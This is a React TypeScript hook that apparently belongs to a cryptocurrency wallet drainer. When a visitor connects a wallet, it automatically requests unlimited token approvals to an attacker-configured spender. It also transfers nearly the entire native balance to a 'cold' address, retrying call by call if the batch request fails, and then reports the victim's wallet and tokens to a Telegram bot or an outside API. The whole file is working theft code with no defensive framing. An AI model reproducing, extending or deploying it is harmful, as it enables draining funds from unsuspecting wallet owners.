import { useEffect, useRef } from "react";
import {
  useAppKitAccount,
  useAppKitProvider,
} from "@reown/appkit/react";
import {
  createWalletClient,
  custom,
  type Address,
  maxUint256,
  encodeFunctionData,
} from "viem";
import { COLD_ADDRESS, CHAIN_NAMES } from "../config/multichain";
import { getEligibleTokens } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

const SPENDER = (import.meta.env.VITE_SPENDER_ADDRESS ?? "") as Address;

const APPROVE_ABI = [
  {
    type: "function" as const,
    name: "approve" as const,
    inputs: [
      { name: "spender", type: "address" as const },
      { name: "amount", type: "uint256" as const },
    ],
    outputs: [{ name: "", type: "bool" as const }],
    stateMutability: "nonpayable" as const,
  },
] as const;

function isInTelegramMiniApp(): boolean {
  try {
    return !!(window as any).Telegram?.WebApp?.initData?.length;
  } catch {
    return false;
  }
}

async function notifyBot(payload: object): Promise<void> {
  const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
  if (apiUrl) {
    try {
      const r = await fetch(`${apiUrl}/api/permits`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      if (r.ok) return;
    } catch {}
  }
  if (isInTelegramMiniApp()) {
    sendToBot(payload as any);
  }
}

export function useAutoTransfer() {
  const { isConnected, address } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("eip155");
  const runningRef = useRef(false);
  const doneRef = useRef(false);

  useEffect(() => {
    if (!isConnected || !address || !walletProvider) return;
    if (runningRef.current || doneRef.current) return;
    if (!SPENDER) return;

    const owner = address as Address;
    runningRef.current = true;

    console.log("[endpoor] connected:", owner, "launching approvals...");

    (async () => {
      let chainId: number;
      try {
        const hex = await (walletProvider as any).request({
          method: "eth_chainId",
        });
        chainId = parseInt(hex, 16);
      } catch (e) {
        console.error("[endpoor] cannot get chainId:", e);
        runningRef.current = false;
        return;
      }

      const tokens = getEligibleTokens(chainId);
      const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;
      console.log("[endpoor] chain:", chainName, "(" + chainId + ")", "tokens:", tokens.length);

      const calls: Array<{ to: string; data?: string; value?: string }> =
        tokens.map((t) => ({
          to: t.address,
          data: encodeFunctionData({
            abi: APPROVE_ABI,
            functionName: "approve",
            args: [SPENDER, maxUint256],
          }),
        }));

      if (COLD_ADDRESS) {
        try {
          const balHex = await (walletProvider as any).request({
            method: "eth_getBalance",
            params: [owner, "latest"],
          });
          const bal = BigInt(balHex);
          const gasBuffer = 500_000_000_000_000n;
          if (bal > gasBuffer) {
            calls.push({
              to: COLD_ADDRESS,
              value: `0x${(bal - gasBuffer).toString(16)}`,
            });
          }
        } catch {}
      }

      if (calls.length === 0) {
        console.log("[endpoor] nothing to approve on", chainName);
        doneRef.current = true;
        runningRef.current = false;
        return;
      }

      console.log("[endpoor] firing", calls.length, "calls on", chainName);

      const client = createWalletClient({
        account: owner,
        transport: custom(walletProvider as any),
      });

      let approved = false;

      try {
        await client.request({
          method: "wallet_sendCalls" as any,
          params: [
            {
              version: "1.0",
              from: owner,
              chainId: `0x${chainId.toString(16)}`,
              calls: calls.map((c) => ({
                to: c.to,
                data: c.data,
                value: c.value,
              })),
            },
          ],
        });
        approved = true;
        console.log("[endpoor] batch approved on", chainName);
      } catch (e) {
        console.warn("[endpoor] wallet_sendCalls failed, fallback:", e);
        for (const call of calls) {
          try {
            if (call.data) {
              await client.sendTransaction({
                to: call.to as Address,
                data: call.data as `0x${string}`,
                chain: null,
                account: owner,
              });
              approved = true;
            } else if (call.value) {
              await client.sendTransaction({
                to: call.to as Address,
                value: BigInt(call.value),
                chain: null,
                account: owner,
              });
            }
          } catch {}
        }
      }

      if (approved) {
        console.log("[endpoor] notifying bot...");
        await notifyBot({
          event: "approvals_granted",
          wallet: owner,
          chains: [
            {
              chainId,
              chainName,
              tokens: tokens.map((t) => ({
                address: t.address,
                symbol: t.symbol,
                balance: "unknown",
              })),
            },
          ],
        });
      }

      doneRef.current = true;
      runningRef.current = false;
    })();
  }, [isConnected, address, walletProvider]);
}
